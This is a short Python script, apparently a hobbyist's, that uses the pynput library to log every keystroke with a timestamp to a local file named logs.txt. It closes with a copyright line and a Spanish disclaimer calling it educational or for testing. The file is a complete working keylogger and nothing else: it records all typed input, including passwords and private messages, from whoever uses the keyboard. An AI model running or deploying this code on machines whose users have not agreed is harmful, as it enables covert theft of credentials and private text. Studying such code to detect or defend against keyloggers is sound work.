from pynput.keyboard import Key, Listener
import logging

logging.basicConfig(filename=("logs.txt"), level=logging.DEBUG, format="%(asctime)s - %(message)s")

def on_press(key):
    logging.info(str(key))

with Listener(on_press=on_press) as listener:
    listener.join()

#(C)2025, Santi9000.
# Este script es solo para fines educativos o pruebas.
